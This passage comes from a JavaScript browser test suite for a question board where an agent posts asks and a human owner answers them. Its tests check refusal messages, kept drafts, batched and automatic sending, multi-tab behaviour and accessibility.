    assert.equal((await answerTo("one")).choice, null);
    await page.get("document.getElementById('name').focus()");

    // It stands in the row of the open ask, after it.
    await page.tabTo("Title three");
    await page.press("Tab");
    const REMOVE = `document.activeElement.ariaLabel`;
    assert.equal(await page.get(REMOVE), "Remove ask Title three");
    await page.press("Enter");
    assert.equal(await page.get(REMOVE), "Remove without answering? Title three");
    await page.press("Escape");
    assert.equal(await page.get(REMOVE), "Remove ask Title three");
    await page.press("Enter", "Enter");
    await page.until("it is gone", `!${card("three")}`);
    assert.match(await page.focused(), /^There is no open ask[^]*1 for later$/, "the focus is lost");
    return page;
  },

  async "each refusal is explained and the text is kept"() {
    const ids = ["closed", "removed", "gone", "corrected"];
    base = await board("fresh");
    for (const id of ids) await push(id);
    const page = await openTab();
    // The page mustn't learn of the changes below before it sends: its polls wait at the door.
    let release;
    const held = new Promise((done) => (release = done));
    let polls = 0;
    await page.intercept(`${base}/api/board*`, () => (polls++ ? held : null));
    await page.load();
    await page.until("the asks show", card("corrected"));

    await board("withdraw", { id: "closed" });
    await board("remove", { id: "removed" });
    await board("withdraw", { id: "gone" });
    await board("delete", { id: "gone" });
    await push("corrected", { options: OPTIONS.slice(0, 1) });

    const refused = (id, why) => sendRefused(page, id, why);
    await refused("closed", "The agent has closed this ask. Your answer was not saved.");
    await refused("removed", "This ask was removed. Your answer was not saved.");
    await refused("gone", "This ask is no longer on the board. Your answer was not saved.");
    await refused("corrected", "The question has changed since you opened it. Your answer was not saved. Read it again.");

    release(null);
    await page.until("the correction shows", `${card("corrected")}.querySelectorAll(".option").length === 1`);
    for (const id of ["closed", "removed", "gone"]) {
      assert(await page.get(tagged(id, "Not sent")), `${id} looks as if it had gone`);
      await open(page, id);
      assert(await page.get(says(id, `text for ${id}`)), `the text for ${id} is lost`);
      assert(await page.get(says(id, "Your answer was not saved.")), `${id} no longer says why`);
      assert.equal(await page.get(isReady(id)), false, `${id} can still be sent`);
      await click(page, id, "Dismiss");
    }
    assert.equal(await page.get(`Boolean(${card("closed")} || ${card("removed")})`), false, "they are in the archive");
    assert.equal(await page.get(note("corrected")), "text for corrected");
    await open(page, "corrected");
    assert(await page.get(says("corrected", "the option “Remove” is no longer there: choose another one")));
    await page.get(`${card("corrected")}.querySelector("input").click()`);
    await click(page, "corrected", "Checked, keep it");
    await sendAll(page);
    await page.until("the second try is saved", tagged("corrected", "Answered: Keep"));
    return page;
  },

  async "options that come to a question later keep what the owner has begun there, and what is just being sent"() {
    const BARE = { options: [], recommended: undefined };
    const LATER = { options: [{ key: "a", label: "Yes" }, { key: "b", label: "Change something" }], recommended: undefined };
    const shown = (id) => `${card(id)}.querySelectorAll(".option").length === 2`;
    base = await board("fresh");
    const ids = ["words", "press", "sent"];
    for (const id of ids) await push(id, BARE);
    const page = await openTab();
    let release;
    const held = new Promise((done) => (release = done));
    let polls = 0;
    await page.intercept(`${base}/api/board*`, () => (polls++ ? held : null));
    await page.load();
    await page.until("the asks show", card("sent"));
    for (const id of ids) await push(id, LATER);

    // The page doesn't know of them yet.
    await open(page, "sent");
    await page.get(`${card("sent")}.querySelector("textarea").focus()`);
    await page.type("all of it");
    await sendAll(page);
    const why = "The question has changed since you opened it. Your answer was not saved. Read it again.";
    await page.until("the board has refused it", says("sent", why));
    await open(page, "words");
    await page.get(`${card("words")}.querySelector("textarea").focus()`);
    await page.type("half a sent");
    release(null);
    for (const id of ids) await page.until(`${id} has its options`, shown(id));
    assert.deepEqual(await page.get(`["sent", "words"].map((id) => [...cards.values()].find((c) => c.ask.id === id).held.note)`), ["all of it", "half a sent"]);

    assert.equal(await page.get(`document.activeElement === ${card("words")}.querySelector("textarea")`), true);
    await page.type("ence");
    assert.equal(await page.get(note("words")), "half a sentence");
    for (const id of ["words", "sent"]) {
      await open(page, id);
      assert.deepEqual(await page.get(oldParts(id)), ["your note"], id);
      await click(page, id, "Checked, keep it");
    }
    await open(page, "press");
    assert.deepEqual(await page.get(oldParts("press")), []);
    await page.get(`${card("press")}.querySelectorAll("input")[1].click()`);
    await sendAll(page);
    const given = async () => (await Promise.all(ids.map(answerTo))).map((it) => it && [it.choice, it.note]);
    await until("all three are there", async () => (await given()).every(Boolean));
    assert.deepEqual(await given(), [[null, "half a sentence"], ["b", ""], [null, "all of it"]]);
    return page;
  },

  // ---- sending all of it ----

  async "an ask without options asks for words, and no button on it only looks like an answer"() {
    const LABELS = { en: "Write your answer", uk: "Напишіть свою відповідь", ru: "Напишите свой ответ" };
    const BUTTONS = `[...opened.root.querySelectorAll(".tight button")].filter((b) => b.checkVisibility({ visibilityProperty: true })).map((b) => b.dataset.part)`;
    const LABEL = `opened.part.noteLabel.innerText`;
    const PLACES = `[opened.part.later, opened.part.back].map((b) => b.getBoundingClientRect()).map(({ left, top }) => [left, top].map(Math.round))`;
    let last;
    for (const [language, label] of Object.entries(LABELS)) {
      await last?.close();
      await fresh({ language });
      await push("one", { options: [], recommended: undefined });
      const page = (last = await openTab());
      await size(page, 1806, 1018);
      await page.load();
      await page.until("the ask shows", `opened?.ask.id === "one"`);
      assert.deepEqual(await page.get(`[${LABEL}, ${BUTTONS}]`), [label, ["later", "back"]], language);
      assert.equal(await page.get("opened.part.back.disabled"), true, "there is nothing to take back");
      const before = await page.get(PLACES);
      const hint = `document.getElementById(opened.part.note.getAttribute("aria-describedby").split(" ")[1]).textContent`;
      assert.notEqual(await page.get(hint), "", "who listens isn't said at the field");
      await page.get("opened.part.note.focus()");
      await page.type("I did it");
      assert.deepEqual(await page.get(`[${BUTTONS}, opened.part.back.disabled]`), [["later", "back"], false], language);
      assert.deepEqual(await page.get(PLACES), before, "the buttons have moved");
      await sendAll(page);
      await until("the words are the answer", async () => (await answerTo("one"))?.note === "I did it");
      assert.equal((await answerTo("one")).choice, null);
      await page.until("it was the last one", "opened === null");
      await open(page, "one");
      assert.equal(await page.get(hint), "", "an answered ask still says who waits for an answer");

      // With options there is no such button either. "Next ask" stays while it leads somewhere.
      await push("two");
      await page.until("the other one is there", `Boolean(${card("two")})`);
      assert.deepEqual(await page.get(`[${BUTTONS}, ${PLACES}]`), [["next", "later", "back"], before], language);
      await page.get("opened.part.next.click()");
      assert.deepEqual(await page.get(`[opened.ask.id, ${BUTTONS}]`), ["two", ["later", "back"]], language);
      assert.notEqual(await page.get(LABEL), label);
    }
    return last;
  },

  async "a second press on \"Next ask\" meets nothing where no other ask waits"() {
    let last;
    for (const phone of [false, true]) {
      await last?.close();
      const page = (last = await show(["one", "two"], { phone }));
      const PLACE = `(({ left, right }) => [left, right].map(Math.round))(opened.part.later.getBoundingClientRect())`;
      const before = await page.get(PLACE);
      await prepare(page, "one", "a");
      await page.get("opened.part.next.click()");
      assert.deepEqual(await page.get(`[opened.ask.id, opened.part.next.hidden]`), ["two", true]);
      assert.deepEqual(await page.get(PLACE), before, `"Later" has moved, phone: ${phone}`);
      // Wherever the page stands now: what lies in that place is no button.
      const under = await page.get(`((next) => { next.scrollIntoView({ block: "center" }); const { left, top, width, height } = next.getBoundingClientRect(); return document.elementFromPoint(left + width / 2, top + height / 2).closest("button")?.innerText ?? null; })(opened.part.next)`);
      assert.equal(under, null, `phone: ${phone}`);
    }
    return last;
  },

  async "the focus stays in the ask where neither \"Next ask\" nor \"Take back\" is there to take it"() {
    const page = await show(["one"]);
    await page.get(`opened.take({ choice: "a", extra: { words: "for a", data: null, wordsFor: "a", madeFor: 1, template: null } }, true)`);
    await push("one", { question: "Another question?" });
    await page.until("it has to be checked", `opened.old.length > 0`);
    await page.get(`opened.pick("b"); opened.part.extraBack.focus()`);
    await page.press("Enter");
    assert.deepEqual(await page.get(`[opened.part.next.hidden, opened.part.back.disabled, document.activeElement === opened.part.heading]`), [true, true, true]);
    return page;
  },

  async "a second Enter after the last ask was checked sends nothing"() {
    const page = await show(["one"]);
    await prepare(page, "one", "a");
    await push("one", { question: "Another question?" });
    await page.until("it has to be checked", `opened.old.length > 0`);
    await page.get("opened.part.keep.focus()");
    await page.press("Enter");
    assert.equal(await page.get(isReady("one")), true);
    assert.equal(await page.focused(), "Take back", "the focus is lost");
    await page.press("Enter");
    await seconds(0.3);
    assert.equal(await answerTo("one"), null);
    assert.equal(await page.focused(), "Put it back");
    return page;
  },

  async "all that is prepared goes with one press and in one call, and what isn't can be taken back and put back"() {
    const page = await show(["one", "two", "three", "four"]);
    const agent = await agentOf("engineering");
    const { heard } = await agent.listen();
    assert.equal(await page.get(SEND), "Send");
    await sendAll(page);
    await prepare(page, "one", "a");
    assert.equal(await page.get(SEND), "Send 1 answer");
    assert(await page.get(tagged("one", "Ready")));
    await click(page, "one", "Next ask");
    assert(await page.get(tagged("one", "Ready: Keep")));
    assert.equal(await page.get(expanded("two")), true, "the next one opens");
    await prepare(page, "two", null, "my own words");
    await prepare(page, "three", "b", "not sure");
    assert.equal(await page.get(SEND), "Send 3 answers");
    // Half a click away from being sent, and back again.
    await click(page, "three", "Take back");
    const form = `[${card("three")}.querySelector("input:checked")?.value ?? null, ${note("three")}]`;
    assert.deepEqual([await page.get(SEND), ...(await page.get(form))], ["Send 2 answers", null, ""]);
    await click(page, "three", "Put it back");
    assert.deepEqual([await page.get(SEND), ...(await page.get(form))], ["Send 3 answers", "b", "not sure"]);
    await click(page, "three", "Take back");
    assert.equal(sendings(page), 0, "something went before the press");
    for (const id of ["one", "two", "three"]) assert.equal(await answerTo(id), null);

    await sendAll(page);
    await page.until("both are sent", `${tagged("one", "Answered: Keep")} && ${tagged("two", "Answered in your own words")}`);
    assert.equal(sendings(page), 1);
    await page.until("it is said", `${HEARD}.startsWith("2 answers sent: Title one, Title two.")`);
    assert.equal(await page.get(TOLD), "", "it asks for a look at what went well");
    assert.equal(await page.focused(), "2 answers sent");
    assert.equal(await page.get(expanded("two")), false, "a sent one stays open");
    assert.equal(await answerTo("three"), null);
    // The agent that waited got both at once.
    assert.deepEqual((await heard).asks.map(({ id }) => id), ["one", "two"]);
    assert.equal(await page.get(SEND), "2 answers sent");

    // One that is changed counts again, and goes back to what was sent.
    await open(page, "one");
    await page.get(`${card("one")}.querySelector("input[value=b]").click()`);
    assert.equal(await page.get(SEND), "Send 1 answer");
    assert(await page.get(says("one", "Not sent yet. Until then your earlier answer counts.")));
    await click(page, "one", "Take back");
    assert.equal(await page.get(`${card("one")}.querySelector("input:checked").value`), "a");
    assert.equal(await page.get(SEND), "Send");
    await click(page, "one", "Clear choice");
    assert(await page.get(says("one", "Nothing is marked, so your earlier answer still counts.")));
    assert.equal(await page.get(SEND), "Send");
    // A note that went with "later" can become the answer as it is.
    await prepare(page, "four", null, "in spring");
    await click(page, "four", "Later");
    await page.until("it is put off", tagged("four", "Later"));
    assert.equal(await page.get(SEND), "Send");
    await open(page, "four");
    await click(page, "four", "This is my answer");
    await sendAll(page);
    await page.until("it is sent", tagged("four", "Answered in your own words"));
    assert.equal((await answerTo("four")).note, "in spring");
    return page;
  },

  async "one that the board refuses holds up no other, is named with the reason, and keeps what was prepared"() {
    const page = await show(["fine", "corrected", "closed", "removed", "marked"], { phone: true });
    await prepare(page, "marked", "a");
    await push("marked", { options: SWAPPED });
    await page.get("document.activeElement.blur()");
    await page.until("it is said beside the button", `${TOLD} === "1 to check"`);
    assert.equal(await page.get(SEND), "Send");
    const poll = await holdBoard(page);
    await poll.hold();
    for (const id of ["fine", "corrected", "removed"]) await prepare(page, id, "b", `text for ${id}`);
    await prepare(page, "closed", "b");
    assert.equal(await page.get(SEND), "Send 4 answers");
    assert.equal(await page.get(TOLD), "1 to check");
    await push("corrected", { options: SWAPPED });
    await board("withdraw", { id: "closed" });
    await board("remove", { id: "removed" });
    await page.get("document.activeElement.blur()");
    await sendAll(page);
    await page.until("each is told", `${HEARD}.startsWith("1 answer sent: Title fine. Not sent:")`);
    for (const told of [
      "Title corrected. The question has changed since you opened it.",
      "Title closed. The agent has closed this ask.",
      "Title removed. This ask was removed.",
    ]) assert((await page.get(HEARD)).includes(told), `${told}\n${await page.get(HEARD)}`);
    assert.equal(await page.get(TOLD), "4 to check");
    await oneRow(page, "with four to check");
    assert.equal((await answerTo("fine")).note, "text for fine");
    for (const id of ["corrected", "marked"]) assert.equal(await answerTo(id), null);
    poll.release();
    await page.until("the board was read", tagged("corrected", "Check it first"));
    assert.equal(await page.get(note("corrected")), "text for corrected");
    // An option alone isn't lost without a word either.
    await open(page, "closed");
    assert(await page.get(`${says("closed", "Your answer was not saved.")} && ${card("closed")}.querySelector("blockquote").innerText === "Remove"`));
    await open(page, "removed");
    assert(await page.get(says("removed", "text for removed")));
    await open(page, "corrected");
    assert(await page.get(says("corrected", "Your answer was not saved.")));

    // The way on: each press leads to the next one, and what is done with is no longer counted.
    const led = [];
    for (let presses = 0; presses < 5; presses++) {
      await tap(page, "send-trouble");
      led.push((await page.focused()).match(/^Title (\w+)/)?.[1]);
      assert.equal(await page.get(`${HEAD}.top >= 0 && ${HEAD}.bottom <= ${ZONE}.top`), true, `${led.at(-1)} is out of sight`);
    }
    assert.deepEqual([...led.slice(0, 4)].sort(), ["closed", "corrected", "marked", "removed"]);
    assert.equal(led[4], led[0], "it doesn't start again");
    const inOrder = await page.get(`[...document.querySelectorAll("#list .title")].map((h) => h.innerText.match(/Title (\\w+)/)[1])`);
    assert.deepEqual(led.slice(0, 4), inOrder.filter((id) => led.includes(id)), "not in the order of the page");
    assert.equal(await page.get(expanded("corrected")), true);
    await click(page, "corrected", "Checked, keep it");
    assert.equal(await page.get(TOLD), "3 to check");
    for (const id of ["closed", "removed"]) {
      await open(page, id);
      await click(page, id, "Dismiss");
    }
    assert.equal(await page.get(TOLD), "1 to check");
    await tap(page, "send-trouble");
    assert.match(await page.focused(), /^Title marked/);
    await click(page, "marked", "Checked, keep it");
    assert.equal(await page.get(TOLD), "");
    assert.equal(await page.get(SEND), "Send 2 answers");
    await sendAll(page);
    await page.until("the rest is sent", `${tagged("corrected", "Answered: Keep")} && ${tagged("marked", "Answered: Remove them all")}`);
    return page;
  },

  async "an answer that is too long for one call holds up no other, and what is written meanwhile stays"() {
    const page = await show(["one", "two", "three"]);
    for (const id of ["one", "three"]) await prepare(page, id, "a", `text for ${id}`);
    await prepare(page, "two", "a");
    // Pasted: typed, it takes the browser seconds.
    await page.get(`{
      const field = ${card("two")}.querySelector("textarea");
      field.value = "x".repeat(300_000);
      field.dispatchEvent(new Event("input", { bubbles: true }));
    }`);
    let release;
    const held = new Promise((done) => (release = done));
    await page.intercept(`${base}/api/answers`, () => held);
    await sendAll(page);
    await page.until("it is on its way", `${SEND} === "Sending…"`);
    await sendAll(page);
    await open(page, "three");
    await page.get(`${card("three")}.querySelector("textarea").focus()`);
    await page.type(" and more");
    release(null);
    await page.until("the long one is named", `${HEARD}.startsWith("2 answers sent: Title one, Title three. Not sent: Title two. Your text is too long.")`);
    assert.equal(await page.get(TOLD), "Not sent: Title two Your text is too long.");
    assert.equal(await page.get(expanded("three")), true, "what the owner writes on has gone from the screen");
    assert.equal(await page.get(`document.activeElement === ${card("three")}.querySelector("textarea")`), true, "the focus was taken");
    await open(page, "two");
    assert(await page.get(says("two", "Your text is too long.")));
    assert.equal((await answerTo("one")).note, "text for one");
    assert.equal((await answerTo("three")).note, "text for three");
    assert.equal(await answerTo("two"), null);
    assert.equal(await page.get(`${note("two")}.length`), 300_000);
    assert.equal(await page.get(note("three")), "text for three and more");
    assert.equal(await page.get(isReady("three")), true);
    return page;
  },

  async "what a lost reply saved is told by the board, and the rest is still there to send"() {
    const page = await show(["one", "two"]);
    await size(page, NARROW);
    const signedIn = await board("signed-in");
    for (const id of ["one", "two"]) await prepare(page, id, "a", `text for ${id}`);
    const poll = await holdBoard(page, async ({ postData }) => {
      const { answers } = JSON.parse(postData);
      delete answers.two;
      assert((await send("answers", { answers }, signedIn)).ok);
      await poll.hold();
      return "lost";
    });
    await sendAll(page);
    await page.until("it doesn't say more than it knows", `${HEARD} === "2 answers not confirmed. Checking…"`);
    assert.equal(await page.get(TOLD), "2 no reply");
    for (const id of ["two", "one"]) {
      await open(page, id);
      assert(await page.get(says(id, NO_REPLY)), `${id} doesn't say why`);
    }
    await oneRow(page, "without a reply");
    await page.get(`${card("one")}.querySelector("textarea").focus()`);
    await page.type(", and more");
    poll.release();
    await page.until("each has its own word", `${HEARD}.startsWith("1 answer sent: Title one. Not sent: Title two. Not sent. Send it again.")`);
    assert.equal(await page.get(TOLD), "1 not sent");
    // What was written on is a change to an answer that this page has given itself.
    assert.equal((await answerTo("one")).note, "text for one");
    assert.equal(await page.get(note("one")), "text for one, and more");
    assert(await page.get(says("one", "Not sent yet. Until then your earlier answer counts.")));
    assert.equal(await page.get(SEND), "Send 2 answers");
    assert.equal(await page.get(note("two")), "text for two");
    return page;
  },

  async "what is prepared outlives a reload, and leaving with it is asked about first"() {
    const page = await show(["one", "two"]);
    await page.tabTo("Title one");
    await page.press("Enter", "Tab", "Space");
    await click(page, "one", "Next ask");
    assert.equal(await page.get(SEND), "Send 1 answer");
    await page.load();
    await page.until("it is still ready", `${card("one")} && ${tagged("one", "Ready: Keep")} && ${SEND} === "Send 1 answer"`);
    assert.deepEqual(page.asked, ["beforeunload"]);
    assert.equal(await page.get(expanded("two")), true, "the next one isn't open");
    await page.tabTo("Send 1 answer");
    await page.press("Enter");
    await page.until("it is sent", tagged("one", "Answered: Keep"));
    await page.load();
    await page.until("the board shows", card("one"));
    assert.equal(page.asked.length, 1, "it asks with nothing to lose");
    return page;
  },

  async "it sends by itself once the owner is away, starts again at each sign of them, and moves nothing"() {
    const page = await show(["one", "two", "three"], { autoSend: LONG });
    assert.equal(await page.get(`document.getElementById("by-itself").checked`), false, "it is on already");
    await prepare(page, "one", "a");
    await prepare(page, "two", null, "half a sent");
    await away(page, LONG);
    await seconds(1.5);
    assert.equal(sendings(page), 0, "it went without being asked to");
    assert.equal(await page.get(NOTE), "");
    await byItself(page);
    assert.equal(await page.get(`document.getElementById("by-itself-text").textContent`), "Send by itself after 1 minute without activity");
    assert.equal(await page.get(NOTE), "Sends in 60 s");
    for (const [name, sign] of Object.entries(SIGNS)) {
      await away(page, LONG / 2);
      assert(await page.get(`${FILLED} >= 0.5`), "the button doesn't fill");
      assert.match(await page.get(NOTE), /^Sends in [23]0 s$/);
      await sign(page);
      await page.until(`${name} starts the time again`, `${FILLED} < 0.4`);
    }
    assert.equal(sendings(page), 0);
    // The page moves by itself, and a browser reports that as a move of a pointer at rest.
    await page.get(`window.dispatchEvent(new PointerEvent("pointermove", { screenX: 7, screenY: 7 }))`);
    await away(page, LONG / 2);
    await page.get(`window.dispatchEvent(new PointerEvent("pointermove", { screenX: 7, screenY: 7 }))`);
    assert(await page.get(`Date.now() - quietSince >= ${LONG * 500}`), "the page's own move counts as the owner's");
    await page.get(`${card("two")}.querySelector("h2").focus({ preventScroll: true }); ${card("two")}.querySelector("textarea").scrollIntoView()`);
    const reading = `${card("two")}.querySelector("textarea").getBoundingClientRect().top`;
    // Chrome keeps a text in its place by itself. Not every browser does.
    await page.get(`document.documentElement.style.overflowAnchor = "none"`);
    const before = await page.get(reading);
    await away(page, LONG);
    await page.until("both are sent", `${tagged("two", "Answered in your own words")} && ${HEARD}.startsWith("2 answers sent without a press: Title one, Title two.")`);
    assert.match(await page.get(SEND), /^2 sent at \d\d:\d\d$/, "the owner who comes back sees nothing of it");
    assert.equal(sendings(page), 1);
    assert.equal(await page.get(expanded("two")), true, "it folded what the owner may be reading");
    assert.match(await page.focused(), /^Title two/);
    assert(Math.abs(await page.get(reading) - before) <= 1, "the text has moved");

    // The wish outlives a reload, and nothing goes while nothing is prepared.
    await page.load();
    await page.until("the board shows", card("three"));
    assert.equal(await page.get(`document.getElementById("by-itself").checked`), true);
    await away(page, LONG);
    await seconds(1.5);
    assert.equal(sendings(page), 1);
    return page;
  },

  async "it never sends by itself what the owner has to look at first"() {
    const page = await show(["sensitive", "unchecked", "refused", "put-off", "elsewhere", "upgraded"], { autoSend: SHORT });
    let refuse = true;
    // No push takes a sensitive ask yet, so the page is told that this one is.
    await page.before(`{
      const now = window.fetch;
      window.fetch = async (path, options) => {
        const reply = await now(path, options);
        if (!path.startsWith("/api/board") || !reply.ok) return reply;
        const board = await reply.json();
        for (const ask of board.asks) if (ask.id === "sensitive") ask.sensitive = true;
        return new Response(JSON.stringify(board));
      };
    }`);
    const busy = { status: 503, body: `{"code":"busy"}` };
    await page.intercept(`${base}/api/a*`, ({ url }) => (refuse && !url.includes("/api/asks/upgraded") ? busy : null));
    await sendAnswer("upgraded", { choice: "a" });
    await page.load();
    await page.until("the asks show", `${card("upgraded")} && ${tagged("upgraded", "Answered: Keep")}`);
    await prepare(page, "refused", "a");
    await sendAll(page);
    await page.until("it is refused", says("refused", "The board is busy."));
    await prepare(page, "put-off", "a");
    await click(page, "put-off", "Later");
    await page.until("so is \"later\"", says("put-off", "The board is busy."));
    refuse = false;
    // A page of an older build didn't keep which answer this was begun after.
    await prepare(page, "upgraded", "b");
    await page.get(`{
      const kept = JSON.parse(sessionStorage.getItem("keelboard.drafts.1"));
      for (const [key, draft] of kept) if (key.startsWith("upgraded")) delete draft.over;
      sessionStorage.setItem("keelboard.drafts.1", JSON.stringify(kept));
    }`);
    // That they were refused outlives a reload.
    await page.load();
    await page.until("the asks show", `${card("upgraded")} && ${tagged("upgraded", "Ready: Remove")}`);
    await open(page, "upgraded");
    assert(await page.get(says("upgraded", "Not sent yet. Until then your earlier answer counts.")));
    for (const id of ["sensitive", "unchecked", "elsewhere"]) await prepare(page, id, "a");
    await push("unchecked", { options: SWAPPED });
    await sendAnswer("elsewhere", { choice: "b" });
    await page.until("both have come", `${tagged("unchecked", "Check it first")} && ${says("elsewhere", "You have answered this somewhere else meanwhile")}`);
    await byItself(page);
    assert.equal(await page.get(SEND), "Send 5 answers");
    assert.equal(await page.get(NOTE), "Not by itself: press the button.");
    await seconds(SHORT + 1.5);
    assert.equal(sendings(page), 1);
    assert.equal(await page.get(FILLED), 0);
    assert.equal((await answerTo("elsewhere")).choice, "b");
    // One that may go is no reason to take the others along.
    await push("fine");
    await page.until("it shows", card("fine"));
    await prepare(page, "fine", "a");
    assert.match(await page.get(NOTE), /^Sends 1 of 6 in/);
    await page.until("it goes alone", tagged("fine", "Ready") + " === false");
    await page.until("it is sent", `${HEARD}.includes(": Title fine.")`);
    for (const id of ["sensitive", "unchecked", "refused", "put-off"]) assert.equal(await answerTo(id), null, id);
    assert.equal((await answerTo("upgraded")).choice, "a");
    assert.equal((await answerTo("elsewhere")).choice, "b", "the newer answer is overwritten");
    // What is kept names the ask as it was when that was written down, not as it was before a reload.
    const kept = `JSON.parse(sessionStorage.getItem("keelboard.drafts.1")).find(([key]) => key.startsWith("refused"))[1].ask.title`;
    await push("refused", { title: "Title refused, corrected" });
    await page.until("the correction shows", says("refused", "corrected"));
    await page.get(`[...cards.values()].find((c) => c.ask.id === "refused").holdBack()`);
    assert.equal(await page.get(kept), "Title refused, corrected");
    return page;
  },

  async "taking an answer back and putting it back doesn't let it go by itself"() {
    const page = await show(["crossed", "refused"], { autoSend: LONG });
    await byItself(page);
    const waits = "Not by itself: press the button.";

    // Answered on another device while it was taken back.
    await prepare(page, "crossed", "a");
    await click(page, "crossed", "Take back");
    await sendAnswer("crossed", { choice: "b" });
    await page.until("the other answer shows", tagged("crossed", "Answered: Remove"));
    await click(page, "crossed", "Put it back");
    assert.equal(await page.get(SEND), "Send 1 answer");
    assert.equal(await page.get(NOTE), waits);
    await click(page, "crossed", "Take back");

    // Refused, so it waits for a press.
    await prepare(page, "refused", "a");
    await page.intercept(`${base}/api/answers`, () => ({ status: 503, body: `{"code":"closing"}` }));
    await sendAll(page);
    await page.until("it is refused", `${TOLD}.startsWith("Not sent: Title refused")`);
    assert.equal(await page.get(NOTE), waits);
    await click(page, "refused", "Take back");
    await click(page, "refused", "Put it back");
    assert.equal(await page.get(SEND), "Send 1 answer");
    assert.equal(await page.get(NOTE), waits);
    // Over a reload too.
    await page.load();
    await page.until("it is still there", `${card("refused")} && ${SEND} === "Send 1 answer"`);
    assert.equal(await page.get(NOTE), waits);
    return page;
  },

  async "of two tabs whose time ends together one sends, and the other sees it"() {
    const first = await show(["one"], { autoSend: LONG });
    const second = await openTab({ beside: first });
    await second.load();
    await second.until("the board shows", card("one"));
    await byItself(first);
    for (const [page, choice] of [[first, "a"], [second, "b"]]) await prepare(page, "one", choice);
    // The first one's answer is slow on its way: without a turn the second one would pass it.
    await first.intercept(`${base}/api/answers`, async () => (await seconds(0.7), null));
    await first.get("void sendByItself()");
    await until("the first one is on its way", () => sendings(first));
    await second.get("void sendByItself()");
    await first.until("it is sent", `${HEARD}.includes("sent without a press")`);
    await second.until("the second one waits", `!busy && ${says("one", "You have answered this somewhere else meanwhile")}`);
    assert.equal(sendings(second), 0);
    assert.equal((await answerTo("one")).choice, "a");
    assert.equal(await second.get(NOTE), "Not by itself: press the button.");

    // What the owner does while it waits or reads ends it.
    const poll = await holdBoard(second);
    await second.get(`${card("one")}.querySelector("textarea").focus()`);
    await click(second, "one", "Take back");
    await prepare(second, "one", "b");
    await poll.hold();
    await second.get("void sendByItself()");
    await second.get(`${listed("one")}.click()`);
    poll.release();
    await second.until("it has read the board", "!busy");
    assert.equal(sendings(second), 0, "a click is no sign of the owner");
    return first;
  },

  async "it doesn't send by itself right after a sleep, a lost connection, or what another tab has done"() {
    const page = await show(["one"], { autoSend: LONG });
    await byItself(page);
    await prepare(page, "one", "a");
    // The device's clock goes on during a sleep, the page's steady one doesn't. A short nap is enough.
    await away(page, LONG - 6);
    await page.get(`{ const now = Date.now.bind(Date); Date.now = () => now() + 8_000; }`);
    await page.until("the time starts again", "Date.now() - quietSince < 20_000");
    assert.equal(sendings(page), 0, "it went on waking up");
    await away(page, LONG);
    await page.until("it goes after that", tagged("one", "Answered: Keep"));

    // A clock that goes on through a sleep: then the tick is late.
    await page.get(`${card("one")}.querySelector("input[value=b]").click()`);
    await page.get(`ticked.wall -= 60_000; ticked.steady -= 60_000; quietSince -= 60_000; tick()`);
    assert(await page.get("Date.now() - quietSince < 20_000"), "it takes the sleep for a quiet time");
    // A hidden tab's timer is that late every time.
    await visit(page, true);
    await page.get(`ticked.wall -= 60_000; ticked.steady -= 60_000; quietSince -= 30_000; tick()`);
    assert(await page.get("Date.now() - quietSince >= 30_000"), "a hidden tab never gets there");
    await visit(page, false);

    await board("stop");
    await page.until("the connection is lost", shows("No connection."));
    assert.equal(await page.get(NOTE), "Not by itself while there is no connection.");
    await away(page, LONG);
    assert.equal(await page.get(FILLED), 0, "it fills although it won't send");
    await seconds(1.5);
    assert.equal(sendings(page), 1);
    await board("start");
    await page.until("it starts again", `${shows("Updates by itself")} && ${NOTE}.startsWith("Sends in")`);
    assert(await page.get("Date.now() - quietSince < 20_000"), "the time without a connection counts");
    await away(page, LONG);
    await page.until("it goes", tagged("one", "Answered: Remove"));

    // The owner works in another tab, and this one is hidden: it keeps still, and overwrites nothing.
    const other = await openTab({ beside: page });
    await other.load();
    await other.until("the wish is this browser's", `${card("one")} && document.getElementById("by-itself").checked`);
    await page.get(`${card("one")}.querySelector("input[value=a]").click()`);
    await visit(page, true);
    await away(page, LONG / 2);
    // Told at most once a second.
    await seconds(1.1);
    await SIGNS.mouse(other);
    await page.until("the hidden one hears of the owner", "Date.now() - quietSince < 20_000");
    await prepare(other, "one", null, "newer");
    await sendAll(other);
    await other.until("the other tab's is sent", `${HEARD}.includes("Title one")`);
    await away(page, LONG);
    await page.until("it has looked at the board", `!busy && ${says("one", "You have answered this somewhere else meanwhile")}`);
    assert.equal(sendings(page), 2);
    assert.equal((await answerTo("one")).note, "newer", "the hidden tab has overwritten it");
    assert.equal(await page.get(SEND), "Send 1 answer", "what was prepared here is lost");
    await visit(page, false);
    await byItself(other);
    await page.until("it is off in each tab", `!document.getElementById("by-itself").checked`);
    return page;
  },

  async "the time is a text, is said once, and nothing moves for who doesn't want that"() {
    const page = await show(["one"], { autoSend: 12 });
    await page.send("Emulation.setEmulatedMedia", { features: [{ name: "prefers-reduced-motion", value: "reduce" }] });
    await prepare(page, "one", "a");
    await byItself(page);
    await page.get(`{
      window.said = [];
      new MutationObserver(() => window.said.push(document.getElementById("announcer").textContent))
        .observe(document.getElementById("announcer"), { childList: true });
      quietSince -= 9_000;
    }`);
    await page.until("the text shows it", `${NOTE} === "Sends in 10 s"`);
    assert.equal(await page.get(`getComputedStyle(document.getElementById("send-both"), "::before").display`), "none");
    const button = (await page.spoken()).find((n) => n.role === "button" && n.name === "Send 1 answer");
    assert(button, "the button has no name");
    await page.until("it is sent", `${HEARD}.includes("sent without a press")`);
    const said = await page.get("window.said");
    const warnings = said.filter((words) => words.startsWith("1 answer will be sent in 10 s. Press any key to wait."));
    assert.equal(warnings.length, 1, JSON.stringify(said));
    assert(said.length <= 3, JSON.stringify(said));
    return page;
  },

  async "the button is always in sight, over no field that is written in, and takes no room with a phone's keyboard open"() {
    const page = await show(["one", "two", "three"], { phone: true });
    const bar = `document.getElementById("sending").getBoundingClientRect()`;
    const seen = `document.getElementById("send-all").getBoundingClientRect().bottom <= innerHeight && ${bar}.top > 0`;
    for (const at of ["0", "document.body.scrollHeight / 2", "document.body.scrollHeight"]) {
      await page.get(`scrollTo(0, ${at})`);
      assert(await page.get(seen), `out of sight at ${at}`);
    }
    // At the end of the page nothing lies under it.
    assert(await page.get(`document.getElementById("sign-out-everywhere").getBoundingClientRect().bottom <= ${bar}.top`));
    await press(page, "add-device");
    await linkOn(page);
    assert(await page.get(seen), "a long page end pushes it away");
    await press(page, "device-close");
    await page.get("scrollTo(0, 0)");
    for (const id of ["one", "two", "three"]) {
      await open(page, id);
      await page.get(`${card(id)}.querySelector("textarea").focus()`);
      await page.type("words");
